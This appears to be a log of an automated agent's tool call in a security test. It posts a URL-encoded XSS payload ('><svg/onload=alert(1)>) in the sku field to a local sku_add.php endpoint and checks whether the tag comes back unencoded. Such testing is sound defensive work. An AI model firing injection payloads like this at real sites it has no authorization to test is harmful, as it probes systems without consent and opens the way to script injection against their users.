# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check if sku_add.php response contains unencoded svg tag","directly_call_identifier":"test_sku_add_xss_svg_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"sku=%27%3E%3Csvg%2Fonload%3Dalert%281%29%3E\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"id":"test_sku_add_xss","op":"doing"}]}
```

